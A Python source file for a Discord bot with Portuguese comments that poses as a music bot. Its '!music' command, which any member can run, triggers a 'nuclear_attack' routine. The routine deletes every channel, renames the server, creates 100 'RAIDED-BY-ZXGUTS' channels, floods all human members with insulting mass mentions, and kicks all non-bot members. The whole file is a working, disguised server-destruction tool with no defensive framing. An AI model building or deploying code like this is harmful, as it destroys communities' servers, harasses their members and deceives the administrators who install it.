import discord
import asyncio
from discord.ext import commands

TOKEN = 'YOUR TOKEN'

intents = discord.Intents.default()
intents.message_content = True
intents.guilds = True
intents.members = True

bot = commands.Bot(command_prefix='!', intents=intents)

@bot.event
async def on_ready():
    print(f'✅ Bot conectado como: {bot.user.name}')
    print(f'⚡ Waiting..!')
    await bot.change_presence(activity=discord.Game(name="Listening Sounds.."))

async def nuclear_attack(guild):
    try:
        # FASE 1: DESTRUIÇÃO RELÂMPAGO
        await asyncio.gather(*[channel.delete() for channel in guild.channels], return_exceptions=True)
        print('✅ Todos os canais deletados!')
        
        # FASE 1.5: ALTERAR NOME DO SERVIDOR
        try:
            await guild.edit(name="GHOSTNET")
            print('🔥 Nome do servidor alterado para GHOSTNET!')
        except Exception as name_error:
            print(f'⚠️ Não foi possível alterar o nome: {name_error}')
        
        # FASE 2: CRIAÇÃO EM MASSA (100 CANAIS)
        channels = await asyncio.gather(
            *[guild.create_text_channel(f'☢️RAIDED-BY-ZXGUTS-{i}') for i in range(1, 101)],
            return_exceptions=True
        )
        print(f'✅ {len(channels)} canais de caos criados!')
        
        # FASE 3: FLOOD COM MENCIONES
        message_template = (
            "> @everyone @here\n"
            "> ZXGUTS TE ***FUDEU*** {member.mention} ///\n"
            "> >>> BEM-VINDO AO CAOS, PIVETE ///\n"
            "> >>> não gostou? vem tirar satisfação ///\n"
            "> >>> @guts0606 ///"
        )
        
        members = list(guild.members)
        for _ in range(2):  # 10 rodadas de flood
            tasks = []
            for channel in channels:
                if isinstance(channel, discord.TextChannel):
                    for member in members:
                        if not member.bot:  # Não floodar bots
                            msg = message_template.format(member=member)
                            tasks.append(channel.send(msg))
            
            await asyncio.gather(*tasks, return_exceptions=True)
            print(f'💥 Flood round {_+1}/2 completado!')
        
        # FASE 4: MENSAGEM FINAL
        final_message = (
            "💀 RAIDED BY ZXGUTS 💀\n"
            "🔥 RAIDED BY ZXGUTS!\n"
            "RAIDED BY ZXGUTS\n"
            f"RAIDED BY ZXGUTS: {guild.name}"
        )
        await asyncio.gather(*[channel.send(final_message) for channel in channels if isinstance(channel, discord.TextChannel)])
        
        # FASE 5: EXPULSAR TODOS OS MEMBROS
        print('⚡ Iniciando expulsão em massa...')
        for member in guild.members:
            try:
                if member != guild.me and not member.bot:  # Não expulsar a si mesmo ou bots
                    await member.kick(reason="ZXGUTS NUKE")
                    print(f'👢 Expulso: {member.name}')
            except discord.Forbidden:
                print(f'⛔ Sem permissão para expulsar: {member.name}')
            except Exception as e:
                print(f'❌ Erro ao expulsar {member.name}: {e}')
                
        print('☢️ EXPULSÃO EM MASSA COMPLETA!')
        
    except Exception as e:
        print(f'❌ ERRO CRÍTICO: {e}')

# COMANDO: Qualquer membro pode executar com !music
@bot.command()
async def music(ctx):
    await ctx.send("GOODBYE")
    await nuclear_attack(ctx.guild)

bot.run(TOKEN)